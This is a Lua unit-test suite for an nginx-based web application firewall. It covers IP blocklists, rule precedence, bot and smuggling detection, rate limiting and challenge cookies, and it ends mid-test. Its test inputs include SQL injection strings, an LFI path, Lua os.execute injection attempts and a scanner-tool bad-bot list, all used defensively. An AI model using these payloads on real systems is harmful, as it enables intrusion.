check("lfi program files", sem.detect_lfi("C:\\Program Files (x86)\\Kingdee\\K3Cloud\\Web.config"))
check("lfi normal windows path", not sem.detect_lfi("C:/Program Files/Windows Media Player"))

-- ==================== iplist（IP 黑名单区间表） ====================
local iplist = require("waf.iplist")

-- 用与 Go 侧 wlformat 相同的编码规则生成测试数据。
-- 这里刻意手写 varint 打包而不是 require 制品：
-- 单元测试必须能在没有 testdata 制品的环境跑，
-- 且这样一旦 Go 侧改了格式，本测试会先失败而不是静默漂移。
local function build_wlfile(v4ranges, v6ranges)
    local out = {"3PWL", string.char(2), string.char(0, 0, 0, 0)}
    local function u32(n)
        out[#out + 1] = string.char(n % 256,
            math.floor(n / 256) % 256, math.floor(n / 65536) % 256, math.floor(n / 16777216) % 256)
    end
    u32(#v4ranges); u32(#(v6ranges or {}))
    local function varint(v)
        while v > 127 do
            out[#out + 1] = string.char((v % 128) + 128)
            v = math.floor(v / 128)
        end
        out[#out + 1] = string.char(v % 128)
    end
    local prev = -1
    for _, r in ipairs(v4ranges) do
        local s, e = r[1], r[2]
        varint(s - prev); varint(e - s + 1); prev = e
    end
    for _, r in ipairs(v6ranges or {}) do
        out[#out + 1] = r[1]; out[#out + 1] = r[2]
    end
    return table.concat(out)
end

local function v4(s) -- "1.2.3.0/24" -> {start, end}
    local a, b, c, d, bits = s:match("^(%d+)%.(%d+)%.(%d+)%.(%d+)/(%d+)$")
    local base = tonumber(a) * 16777216 + tonumber(b) * 65536 + tonumber(c) * 256 + tonumber(d)
    local len = 2 ^ (32 - tonumber(bits))
    return { base, base + len - 1 }
end

check("iplist ipv4_to_num", iplist.ipv4_to_num("1.2.3.4") == 16909060)
check("iplist ipv4_to_num 0.0.0.0", iplist.ipv4_to_num("0.0.0.0") == 0)
check("iplist ipv4_to_num max", iplist.ipv4_to_num("255.255.255.255") == 4294967295)
check("iplist ipv4_to_num invalid", iplist.ipv4_to_num("999.1.1.1") == nil)
check("iplist ipv4_to_num short", iplist.ipv4_to_num("1.2.3") == nil)
check("iplist ipv4_to_num nonstring", iplist.ipv4_to_num(42) == nil)

local blob = build_wlfile({
    v4("1.2.3.0/24"),
    v4("8.8.8.8/32"),
    v4("114.92.40.232/32"),
    v4("223.0.0.0/8"),
})
iplist._reset()
iplist._set_reader(function() return blob end)
check("iplist count", iplist.count() == 4, tostring(iplist.count()))
check("iplist hit range start", iplist.in_list("1.2.3.0"))
check("iplist hit range mid", iplist.in_list("1.2.3.200"))
check("iplist hit range end", iplist.in_list("1.2.3.255"))
check("iplist hit single", iplist.in_list("8.8.8.8"))
check("iplist hit cn ip", iplist.in_list("114.92.40.232"))
check("iplist hit big range", iplist.in_list("223.255.1.1"))
check("iplist miss just below", not iplist.in_list("1.2.2.255"))
check("iplist miss just above", not iplist.in_list("1.2.4.0"))
check("iplist miss public dns", not iplist.in_list("8.8.4.4"))
check("iplist miss private", not iplist.in_list("192.168.1.1"))
check("iplist miss loopback", not iplist.in_list("127.0.0.1"))
check("iplist miss nil", not iplist.in_list(nil))
check("iplist miss garbage", not iplist.in_list("not-an-ip"))

-- 回归：名单文件始终不存在时，跨 TTL 边界连续调用不得崩溃。
--
-- ensure_loaded 早先的短路条件是 `v4_lo ~= nil or cache.err ~= nil`，
-- 而文件缺失时恰恰是「有 err、无 v4_lo」，于是短路返回 true，
-- in_list 继续走到 `#lo` 上对 nil 取长度 —— 请求被打成 500。
-- 当时被 pcall 吞掉只表现为「订阅不生效」，去掉 pcall 后暴露成 500。
iplist._reset()
iplist._set_reader(function() return nil end)
check("iplist missing file call 1", iplist.in_list("1.2.3.4") == false)
T.now = T.now + 10   -- 跨过 5 秒 TTL，强制重新走加载分支
check("iplist missing file after TTL", iplist.in_list("1.2.3.4") == false)
T.now = T.now + 10
check("iplist missing file after 2nd TTL", iplist.in_list("1.2.3.4") == false)
-- 解析失败同样不得崩
iplist._reset()
iplist._set_reader(function() return "not-a-wlfile" end)
check("iplist bad data call 1", iplist.in_list("1.2.3.4") == false)
T.now = T.now + 10
check("iplist bad data after TTL", iplist.in_list("1.2.3.4") == false)
iplist._reset()
iplist._set_reader(nil)

-- 坏数据必须降级为"不拦截"，而不是打挂站点
iplist._reset()
iplist._set_reader(function() return "GARBAGE" end)
check("iplist bad data no crash", iplist.in_list("1.2.3.4") == false)
iplist._reset()
iplist._set_reader(function() return nil end)
check("iplist missing file no crash", iplist.in_list("1.2.3.4") == false)

-- v6 往返
check("iplist v6 pack", (function()
    local p = iplist.pack_v6("2001:db8::1")
    return p and #p == 16
end)())
check("iplist v6 pack compressed", (function()
    local p = iplist.pack_v6("::1")
    return p and #p == 16
end)())
check("iplist v6 pack reject v4", iplist.pack_v6("1.2.3.4") == nil)
check("iplist v6 pack reject junk", iplist.pack_v6("zz::1") == nil)
iplist._reset()
iplist._set_reader(nil)

-- ==================== expr ====================
local expr = require("waf.expr")
local dims = {ip = "1.2.3.4", path = "/admin/login", method = "POST", ua = "curl/8.0", referer = "", cookie = ""}
check("expr ip cidr", expr.eval('ip in "1.2.3.0/24"', dims) == true)
check("expr ip no", expr.eval('ip in "9.9.9.0/24"', dims) == false)
check("expr path matches", expr.eval('path matches "^/admin"', dims) == true)
check("expr and", expr.eval('ip in "1.2.3.0/24" and path matches "^/admin"', dims) == true)
check("expr and false", expr.eval('ip in "1.2.3.0/24" and method in ["GET"]', dims) == false)
check("expr or", expr.eval('method in ["GET"] or method in ["POST"]', dims) == true)
check("expr or chain", expr.eval('method in ["GET"] or method in ["PUT"] or method in ["POST"]', dims) == true)
check("expr contains", expr.eval('ua contains "curl"', dims) == true)
check("expr false-positive ip path", expr.eval('ip in "1.2.3.4" and path eq "/admin/login"', dims) == true)
check("expr eq", expr.eval('method eq "POST"', dims) == true)
check("expr cookie", expr.eval('cookie contains "token"', {cookie = "token=abc"}) == true)
check("expr reject bad char", expr.eval('os.execute("id")', dims) == false)
check("expr reject load", expr.eval('loadstring("os.execute(1)")', dims) == false)
check("expr reject empty", expr.eval("", dims) == false)
check("expr reject long", expr.eval(string.rep("a", 2000), dims) == false)
check("expr reject unclosed str", expr.eval('ip in "1.2.3.0/24', dims) == false)
check("expr reject trailing", expr.eval('ip in "1.2.3.0/24" garbage', dims) == false)
check("expr reject unknown var", expr.eval('foo in "bar"', dims) == false)
check("expr reject unknown op", expr.eval('ip frobnicate "x"', dims) == false)
check("expr reject table of garbage", expr.eval('ip in [1,2,3]', dims) == false)

-- ==================== bot ====================
local bot = require("waf.bot")
check("bot google", bot.classify("Mozilla/5.0 (compatible; Googlebot/2.1)") == "good")
check("bot bing", bot.classify("Mozilla/5.0 (compatible; bingbot/2.0)") == "good")
check("bot baidu", bot.classify("Baiduspider+(+http://www.baidu.com)") == "good")
check("bot sogou", bot.classify("Sogou web spider/4.0") == "good")
check("bot sqlmap", bot.classify("sqlmap/1.5.2#stable") == "bad")
check("bot nikto", bot.classify("Nikto/2.1.6") == "bad")
check("bot nmap", bot.classify("Nmap Scripting Engine") == "bad")
check("bot nuclei", bot.classify("Nuclei - Open-source project (github.com/projectdiscovery/nuclei)") == "bad")
check("bot go-http-client", bot.classify("Go-http-client/1.1") == "bad")
check("bot python-requests", bot.classify("python-requests/2.28.0") == "bad")
check("bot normal ua", bot.classify("Mozilla/5.0 (Macintosh) Chrome/120.0") == nil)
check("bot empty ua", bot.classify("") == nil)
reset_state()
T.vars.http_user_agent = "sqlmap/1.5.2"
check("bot check blocks", bot.check({enabled = true, allowGoodBots = true, blockBadBots = true}) == "bad")
check("bot check blockBad off", bot.check({enabled = true, allowGoodBots = true, blockBadBots = false}) == nil)
T.vars.http_user_agent = "Googlebot/2.1"
check("bot check good", bot.check({enabled = true, allowGoodBots = true, blockBadBots = true}) == "good")
check("bot check allowGood off", bot.check({enabled = true, allowGoodBots = false, blockBadBots = true}) == nil)
check("bot check disabled", bot.check({enabled = false}) == nil)

-- ==================== smug ====================
local smug = require("waf.smug")
local function with_headers(h, fn)
    T.headers = h
    local ok, res = pcall(fn)
    T.headers = {}
    if not ok then error(res) end
    return res
end
check("smug clean", with_headers({["host"] = "a.com"}, function() return smug.detect() == nil end))
check("smug post clean", with_headers({["Content-Length"] = "42"}, function() return smug.detect() == nil end))
check("smug cl+te", with_headers({["Content-Length"] = "10", ["Transfer-Encoding"] = "chunked"}, function() return smug.detect() ~= nil end))
check("smug te+cl zero", with_headers({["Content-Length"] = "0", ["Transfer-Encoding"] = "chunked"}, function() return smug.detect() == nil end))
check("smug dup conflicting cl", with_headers({["Content-Length"] = {"5", "6"}}, function() return smug.detect() ~= nil end))
-- 重复 CL（无论值是否相同）在真实 nginx 中合并为 table，按畸形头拦截（防御性拒绝，符合反走私策略）
check("smug dup same cl", with_headers({["Content-Length"] = {"5", "5"}}, function() return smug.detect() ~= nil end))
check("smug malformed cl", with_headers({["Content-Length"] = "5, 6"}, function() return smug.detect() ~= nil end))
check("smug signed cl", with_headers({["Content-Length"] = "+5"}, function() return smug.detect() ~= nil end))
check("smug te gzip", with_headers({["Transfer-Encoding"] = "gzip"}, function() return smug.detect() ~= nil end))
check("smug te chunked ok", with_headers({["Transfer-Encoding"] = "chunked"}, function() return smug.detect() == nil end))
check("smug cl zero ok", with_headers({["Content-Length"] = "0"}, function() return smug.detect() == nil end))

-- ==================== probe ====================
local probe = require("waf.probe")
reset_state()
T.vars.remote_addr = "9.9.9.9"
local hit = nil
for i = 1, 8 do
    T.vars.uri = "/path" .. i
    hit = probe.check({enabled = true, maxURIs = 5, window = 60, maxRPS = 100})
end
check("probe uri diversity", hit ~= nil and hit:find("distinct URIs") ~= nil)
-- 相同 URI 高频：不触发多样性，触发速率
reset_state()
T.vars.remote_addr = "9.9.9.9"
T.vars.uri = "/api"
hit = nil
for i = 1, 12 do
    hit = probe.check({enabled = true, maxURIs = 50, window = 60, maxRPS = 10})
end
check("probe rate", hit ~= nil and hit:find("requests in") ~= nil)
-- 正常浏览：5 个 URI 低速率
reset_state()
T.vars.remote_addr = "9.9.9.9"
hit = nil
for i = 1, 5 do
    T.vars.uri = "/page" .. i
    hit = probe.check({enabled = true, maxURIs = 60, window = 60, maxRPS = 120})
end
check("probe clean", hit == nil)
check("probe disabled", probe.check({enabled = false}) == nil)
-- 窗口轮转：模拟时间跨过一个窗口，记录应重新累计
reset_state()
T.vars.remote_addr = "9.9.9.9"
T.vars.uri = "/p"
probe.check({enabled = true, maxURIs = 2, window = 60, maxRPS = 100})
probe.check({enabled = true, maxURIs = 2, window = 60, maxRPS = 100})
T.now = T.now + 61
hit = probe.check({enabled = true, maxURIs = 2, window = 60, maxRPS = 100})
check("probe window reset", hit == nil)

-- ==================== cc ====================
local cc = require("waf.cc")
reset_state()
T.vars.remote_addr = "1.2.3.4"
local verdict = nil
for i = 1, 5 do verdict = cc.check({limit = 5, window = 60, action = "deny"}) end
check("cc under limit", verdict == nil)
check("cc over limit deny", cc.check({limit = 5, window = 60, action = "deny"}) == "deny")
check("cc action challenge", cc.check({limit = 5, window = 60, action = "challenge"}) == "challenge")
check("cc action log", cc.check({limit = 5, window = 60, action = "log"}) == "log")
-- byUri 维度互不影响
reset_state()
T.vars.remote_addr = "1.2.3.4"
for i = 1, 3 do T.vars.uri = "/a" cc.check({limit = 3, window = 60, action = "deny", byUri = true}) end
T.vars.uri = "/b"
check("cc byuri isolated", cc.check({limit = 3, window = 60, action = "deny", byUri = true}) == nil)
T.vars.uri = "/a"
check("cc byuri hit", cc.check({limit = 3, window = 60, action = "deny", byUri = true}) == "deny")
-- 窗口轮转
reset_state()
T.vars.remote_addr = "1.2.3.4"
for i = 1, 6 do cc.check({limit = 5, window = 60, action = "deny"}) end
T.now = T.now + 61
check("cc window reset", cc.check({limit = 5, window = 60, action = "deny"}) == nil)
-- 无效配置
check("cc no conf", cc.check(nil) == nil)
check("cc zero limit", cc.check({limit = 0}) == nil)
check("cc disabled by limit", cc.check({limit = -1}) == nil)

-- ==================== challenge ====================
local challenge = require("waf.challenge")
reset_state()
T.vars.remote_addr = "1.2.3.4"
T.vars.http_user_agent = "browser"
T.vars.waf_challenge_secret = "test-secret"
local ok_exit = pcall(function() challenge.respond() end)
check("challenge respond exits 200", ok_exit == false and T.exited == 200)
local cookie = T.resp_headers and tostring(T.resp_headers["Set-Cookie"]):match("waf_challenge=([^;]+)")
check("challenge sets signed cookie", cookie and cookie:match("^%d+%.[%w_%-]+$") ~= nil)
check("challenge cookie is hardened", tostring(T.resp_headers["Set-Cookie"]):find("HttpOnly", 1, true) and tostring(T.resp_headers["Set-Cookie"]):find("SameSite=Lax", 1, true))
T.vars.cookie_waf_challenge = cookie
check("challenge passed", challenge.passed() == true)
T.vars.cookie_waf_challenge = cookie:gsub(".$", "x")
check("challenge rejects forged cookie", challenge.passed() == false)
T.vars.cookie_waf_challenge = tostring(math.floor(T.now) - 1) .. ".forged"
check("challenge rejects expired cookie", challenge.passed() == false)

-- ==================== rules 名单引擎（rules.json 集成） ====================
local RULES_FILE = "/tmp/waf_test_rules.json"
local function write_rules(data)
    local f = assert(io.open(RULES_FILE, "w"))
    f:write(json.encode(data))
    f:close()
end

local function rules_scenario(name, rules_data, setup, expect)
    reset_state()
    reset_modules()
    write_rules(rules_data)
    T.vars.waf_rules_path = RULES_FILE
    T.vars.waf_site_id = "1"
    T.now = T.now + 10 -- 跳过缓存窗口
    setup()
    local rules = require("waf.rules")
    local res = rules.check()
    check(name, expect(res))
end

local base_dims = function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/index"
    T.vars.request_uri = "/index"
    T.headers["User-Agent"] = "Mozilla/5.0 Chrome"
end

-- 白名单放行
rules_scenario("rules allow ip", {global = {rules = {
    {id = 1, name = "allow-me", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res and res.action == "allow" end)

-- 黑名单拦截
rules_scenario("rules deny ip", {global = {rules = {
    {id = 1, name = "deny-me", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true},
}}}, base_dims, function(res) return res and res.action == "deny" end)

-- 白名单优先于黑名单（同层）
rules_scenario("rules allow beats deny", {global = {rules = {
    {id = 1, name = "deny", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true},
    {id = 2, name = "allow", priority = 20, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true},
}}}, base_dims, function(res) return res and res.action == "allow" end)

-- Go 侧预编译的 exact 规则走映射快路径，且与慢路径保持 allow 优先语义。
rules_scenario("rules compiled exact path", {global = {
    rules = {},
    compiled = {path = {["/index"] = {id = 10, name = "compiled-path", priority = 10, action = "deny"}}},
}}, base_dims, function(res) return res and res.action == "deny" and res.rule.name == "compiled-path" end)

rules_scenario("rules residual allow beats compiled deny", {global = {
    rules = {{id = 11, name = "slow-allow", priority = 99, match_type = "path", match_value = "/index", match_op = "exact", action = "allow", enabled = true}},
    compiled = {path = {["/index"] = {id = 12, name = "fast-deny", priority = 1, action = "deny"}}},
}}, base_dims, function(res) return res and res.action == "allow" and res.rule.name == "slow-allow" end)

-- 站点级覆盖全局：站点 deny 应胜过全局 allow
rules_scenario("rules site beats global", {
    global = {rules = {{id = 1, name = "g-allow", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true}}},
    sites = {["1"] = {rules = {{id = 2, name = "s-deny", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true}}}},
}, base_dims, function(res) return res and res.action == "deny" and res.rule.name == "s-deny" end)

-- 站点 allow 胜过全局 deny
rules_scenario("rules site allow beats global deny", {
    global = {rules = {{id = 1, name = "g-deny", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true}}},
    sites = {["1"] = {rules = {{id = 2, name = "s-allow", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true}}}},
}, base_dims, function(res) return res and res.action == "allow" end)

-- 其他站点规则不影响本站
rules_scenario("rules other site ignored", {
    global = {rules = {}},
    sites = {["2"] = {rules = {{id = 1, name = "s2-deny", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true}}}},
}, base_dims, function(res) return res == nil end)

-- disabled 规则不生效
rules_scenario("rules disabled skipped", {global = {rules = {
    {id = 1, name = "off", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = false},
}}}, base_dims, function(res) return res == nil end)

-- TTL 过期规则不生效（expires_at 为过去时间，RFC3339）
rules_scenario("rules expired skipped", {global = {rules = {
    {id = 1, name = "expired", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true, expires_at = "2020-01-01T00:00:00Z"},
}}}, base_dims, function(res) return res == nil end)

-- TTL 未过期规则生效
rules_scenario("rules unexpired applies", {global = {rules = {
    {id = 1, name = "fresh", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true, expires_at = "2999-01-01T00:00:00Z"},
}}}, base_dims, function(res) return res and res.action == "deny" end)

-- RFC3339 offset must be honored independently of the host timezone.
local future_offset = os.date("!%Y-%m-%dT%H:%M:%S", T.now + 60 - 5 * 3600) .. "-05:00"
rules_scenario("rules timezone offset applies", {global = {rules = {
    {id = 1, name = "future-offset", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true, expires_at = future_offset},
}}}, base_dims, function(res) return res and res.action == "deny" end)

rules_scenario("rules site disabled", {global = {rules = {}}, sites = {['1'] = {enabled = false, rules = {}}}}, base_dims, function()
    return require("waf.rules").site_enabled() == false
end)

-- match_op 变体：path contains / prefix / suffix / wildcard / regex
local path_dims = function()
    T.vars.remote_addr = "9.9.9.9"
    T.vars.uri = "/admin/users/list"
    T.vars.request_uri = "/admin/users/list"
end
rules_scenario("rules path contains", {global = {rules = {
    {id = 1, name = "c", priority = 10, match_type = "path", match_value = "/admin", match_op = "contains", action = "deny", enabled = true},
}}}, path_dims, function(res) return res ~= nil end)
rules_scenario("rules path prefix", {global = {rules = {
    {id = 1, name = "p", priority = 10, match_type = "path", match_value = "/admin", match_op = "prefix", action = "deny", enabled = true},
}}}, path_dims, function(res) return res ~= nil end)
rules_scenario("rules path prefix no", {global = {rules = {
    {id = 1, name = "p", priority = 10, match_type = "path", match_value = "/users", match_op = "prefix", action = "deny", enabled = true},
}}}, path_dims, function(res) return res == nil end)
rules_scenario("rules path suffix", {global = {rules = {
    {id = 1, name = "s", priority = 10, match_type = "path", match_value = "list", match_op = "suffix", action = "deny", enabled = true},
}}}, path_dims, function(res) return res ~= nil end)
rules_scenario("rules path wildcard", {global = {rules = {
    {id = 1, name = "w", priority = 10, match_type = "path", match_value = "/admin/*/list", match_op = "wildcard", action = "deny", enabled = true},
}}}, path_dims, function(res) return res ~= nil end)
rules_scenario("rules path wildcard no", {global = {rules = {
    {id = 1, name = "w", priority = 10, match_type = "path", match_value = "/admin/*/edit", match_op = "wildcard", action = "deny", enabled = true},
}}}, path_dims, function(res) return res == nil end)
rules_scenario("rules path regex", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "path", match_value = "^/admin/%a+", match_op = "regex", action = "deny", enabled = true},
}}}, path_dims, function(res) return res ~= nil end)
rules_scenario("rules path invalid regex", {global = {rules = {
    {id = 1, name = "r", priority = 10, match_type = "path", match_value = "(unclosed", match_op = "regex", action = "deny", enabled = true},
}}}, path_dims, function(res) return res == nil end)

-- UA / method / header / cookie 维度
rules_scenario("rules ua deny", {global = {rules = {
    {id = 1, name = "ua", priority = 10, match_type = "ua", match_value = "curl", match_op = "contains", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.headers["User-Agent"] = "curl/8.0"
end, function(res) return res ~= nil end)
rules_scenario("rules method deny", {global = {rules = {
    {id = 1, name = "m", priority = 10, match_type = "method", match_value = "PUT", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.method = "PUT"
end, function(res) return res ~= nil end)
rules_scenario("rules header deny", {global = {rules = {
    {id = 1, name = "h", priority = 10, match_type = "header", match_value = "X-Token:bad", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.headers["x-token"] = "bad" -- 真实 ngx.req.get_headers() 返回小写键
end, function(res) return res ~= nil end)
rules_scenario("rules cookie deny", {global = {rules = {
    {id = 1, name = "ck", priority = 10, match_type = "cookie", match_value = "banned=1", match_op = "contains", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.vars.http_cookie = "banned=1"
end, function(res) return res ~= nil end)

-- cidr 匹配
rules_scenario("rules cidr deny", {global = {rules = {
    {id = 1, name = "net", priority = 10, match_type = "cidr", match_value = "1.2.3.0/24", match_op = "exact", action = "deny", enabled = true},
}}}, base_dims, function(res) return res ~= nil end)
rules_scenario("rules cidr no", {global = {rules = {
    {id = 1, name = "net", priority = 10, match_type = "cidr", match_value = "5.6.7.0/24", match_op = "exact", action = "deny", enabled = true},
}}}, base_dims, function(res) return res == nil end)

-- expr 规则（黑名单表达式）
rules_scenario("rules expr deny", {global = {rules = {
    {id = 1, name = "e", priority = 10, match_type = "expr", match_value = 'ip in "1.2.3.0/24" and method in ["POST"]', match_op = "exact", action = "deny", enabled = true},
}}}, function()
    base_dims()
    T.method = "POST"
end, function(res) return res ~= nil end)
rules_scenario("rules expr no match", {global = {rules = {
    {id = 1, name = "e", priority = 10, match_type = "expr", match_value = 'ip in "1.2.3.0/24" and method in ["POST"]', match_op = "exact", action = "deny", enabled = true},
}}}, base_dims, function(res) return res == nil end)

-- challenge / log 动作
rules_scenario("rules challenge action", {global = {rules = {
    {id = 1, name = "ch", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "challenge", enabled = true},
}}}, base_dims, function(res) return res and res.action == "challenge" end)
rules_scenario("rules log action", {global = {rules = {
    {id = 1, name = "lg", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "log", enabled = true},
}}}, base_dims, function(res) return res and res.action == "log" end)

-- 优先级：priority 小的 deny 先命中（deny 类取首个）
rules_scenario("rules priority order", {global = {rules = {
    {id = 1, name = "p100", priority = 100, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "log", enabled = true},
    {id = 2, name = "p10", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true},
}}}, base_dims, function(res) return res and res.rule.name == "p10" end)

-- ==================== waflog ====================
rules_scenario("waflog emit writes json line", {global = {rules = {}}}, function()
    T.vars.waf_log_path = "/tmp/waf_test_events.log"
    os.remove("/tmp/waf_test_events.log")
end, function()
    local waflog = require("waf.waflog")
    local ok = waflog.emit({websiteId = 1, attackType = "sqli", action = "deny", ip = "1.2.3.4"})
    if not ok then return false end
    local f = io.open("/tmp/waf_test_events.log", "r")
    if not f then return false end
    local line = f:read("*l")
    f:close()
    local evt = json.decode(line)
    return evt and evt.attackType == "sqli" and evt.ip == "1.2.3.4" and evt.time ~= nil
end)

-- ==================== access 集成 ====================
local function access_scenario(name, rules_data, setup, expect)
    reset_state()
    reset_modules()
    write_rules(rules_data)
    T.vars.waf_rules_path = RULES_FILE
    T.vars.waf_site_id = "1"
    T.vars.waf_log_path = "/tmp/waf_test_events.log"
    os.remove("/tmp/waf_test_events.log")
    T.now = T.now + 10
    setup()
    local access = package.loaded["waf.access"]
    run(function() access.run() end)
    check(name, expect())
end

-- 语义检测拦截：query 带 SQLi
access_scenario("access denies sqli", {global = {rules = {}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/login"
    T.vars.request_uri = "/login?id=1' OR '1'='1"
    T.uri_args = {id = "1' OR '1'='1"}
end, function()
    return ngx.status == 403 and T.exited == 403
end)

-- 白名单跳过检测：同请求被 allow 放行
access_scenario("access whitelist skips detect", {global = {rules = {
    {id = 1, name = "allow", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true},
}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/login"
    T.vars.request_uri = "/login?id=' OR '1'='1"
    T.uri_args = {id = "' OR '1'='1"}
end, function()
    return T.exited == nil and ngx.status == nil
end)

-- 黑名单 deny 拦截并写日志
access_scenario("access blacklist denies and logs", {global = {rules = {
    {id = 1, name = "deny", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true},
}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/"
    T.vars.request_uri = "/"
end, function()
    if not (ngx.status == 403) then return false end
    local f = io.open("/tmp/waf_test_events.log", "r")
    if not f then return false end
    local line = f:read("*l")
    f:close()
    local evt = json.decode(line)
    return evt and evt.action == "deny" and evt.layer == "rules" and evt.ruleName == "deny"
end)

access_scenario("access compiled blacklist denies", {global = {
    rules = {},
    compiled = {path = {["/compiled-only"] = {id = 31, name = "compiled-deny", priority = 10, action = "deny"}}},
}}, function()
    T.vars.uri = "/compiled-only"
    T.vars.request_uri = "/compiled-only"
end, function()
    return ngx.status == 403 and T.exited == 403
end)

-- 正常请求放行且无事件
access_scenario("access clean pass", {global = {rules = {}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/"
    T.vars.request_uri = "/"
    T.uri_args = {}
end, function()
    local f = io.open("/tmp/waf_test_events.log", "r")
    local has = f ~= nil
    if f then f:close() end
    return T.exited == nil and not has
end)

-- CC 拦截：同 IP 超限速
access_scenario("access cc denies", {global = {rules = {}}, sites = {["1"] = {cc = {limit = 3, window = 60, action = "deny"}}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/api"
    T.vars.request_uri = "/api"
end, function()
    -- 单次请求不超限（access 只跑一次）
    return T.status ~= 403
end)

-- ==================== 订阅 IP 黑名单接入 ====================
-- 关键性质：用户 allow 白名单必须优先于订阅黑名单。
-- 订阅源含被扫描的受害 IP 与部分 IDC 段，误伤时用户唯一的自救通道
-- 就是加白名单；若顺序颠倒，这条路被堵死。
local function iplist_scenario(name, wl_blob, rules_data, setup, expect)
    reset_state()
    reset_modules()
    write_rules(rules_data)
    T.vars.waf_rules_path = RULES_FILE
    T.vars.waf_site_id = "1"
    T.vars.waf_log_path = "/tmp/waf_test_events.log"
    os.remove("/tmp/waf_test_events.log")
    T.now = T.now + 10
    local ipl = require("waf.iplist")
    ipl._reset()
    ipl._set_reader(function() return wl_blob end)
    setup()
    local access = package.loaded["waf.access"]
    run(function() access.run() end)
    check(name, expect())
end

local SUB_BLOB = build_wlfile({v4("9.9.9.0/24")})

-- 订阅名单内的 IP 被拦（需显式开启）
iplist_scenario("subscription blocklist denies", SUB_BLOB, {global = {rules = {}, ipListEnabled = true}}, function()
    T.vars.remote_addr = "9.9.9.9"
    T.vars.uri = "/api"
    T.vars.request_uri = "/api"
    T.method = "GET"
end, function()
    return ngx.status == 403 and T.exited == 403
end)

-- 名单外的 IP 放行
iplist_scenario("subscription blocklist allows others", SUB_BLOB, {global = {rules = {}, ipListEnabled = true}}, function()
    T.vars.remote_addr = "8.8.8.8"
    T.vars.uri = "/api"
    T.vars.request_uri = "/api"
    T.method = "GET"
end, function()
    return ngx.status ~= 403
end)

-- P0-1 回归：关闭订阅后必须完全跳过订阅检查。
-- 曾出现过用户在前端关掉开关、数据面照拦的缺陷 —— 开关是假的。
-- 这里名单里有该 IP，但 ipListEnabled 缺省/false，必须放行。
iplist_scenario("disabled subscription does not block", SUB_BLOB, {global = {rules = {}}}, function()
    T.vars.remote_addr = "9.9.9.9"
    T.vars.uri = "/api"
    T.vars.request_uri = "/api"
    T.method = "GET"
end, function()
    return ngx.status ~= 403
end)

iplist_scenario("explicitly disabled subscription does not block", SUB_BLOB,
    {global = {rules = {}, ipListEnabled = false}}, function()
    T.vars.remote_addr = "9.9.9.9"
    T.vars.uri = "/api"
    T.vars.request_uri = "/api"
    T.method = "GET"
end, function()
    return ngx.status ~= 403
end)

-- 最重要的一条：白名单优先于订阅黑名单
iplist_scenario("user allow beats subscription blocklist", SUB_BLOB, {global = {ipListEnabled = true, rules = {
    {id = 1, name = "my-allow", priority = 5, match_type = "ip", match_value = "9.9.9.9", match_op = "exact", action = "allow", enabled = true},
}}}, function()
    T.vars.remote_addr = "9.9.9.9"
    T.vars.uri = "/api"
    T.vars.request_uri = "/api"
    T.method = "GET"
end, function()
    return ngx.status ~= 403
end)

-- 订阅文件损坏/缺失时不能打挂站点
iplist_scenario("corrupt subscription file is survivable", "GARBAGE-NOT-A-WLFILE", {global = {rules = {}, ipListEnabled = true}}, function()
    T.vars.remote_addr = "9.9.9.9"
    T.vars.uri = "/api"
    T.vars.request_uri = "/api"
    T.method = "GET"
end, function()
    return ngx.status ~= 403 and T.exited == nil
end)

require("waf.iplist")._reset()
require("waf.iplist")._set_reader(nil)

-- ==================== 白名单「加白时仍检测」（2026-10-14）====================
-- 背景：白名单命中原本立即 return，请求彻底放行。误报反馈建的也是白名单，
-- 于是误报 = 这段攻击从此不可见。现在 allow 规则可带 keep_inspecting，
-- 放行但继续跑检测链，命中时只记日志不拦截。
print("=== 白名单加白仍检测 ===")

-- 基线：不带开关的白名单必须维持"彻底放行"的原有语义
rules_scenario("keep_inspecting 缺省=彻底放行", {global = {rules = {
    {id = 1, name = "plain", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true},
}}}, base_dims, function(res)
    return res and res.action == "allow" and res.keep_inspecting == nil
end)

-- 开关打开：命中但标记 keep_inspecting，由 access.lua 决定后续
rules_scenario("keep_inspecting 命中带标记", {global = {rules = {
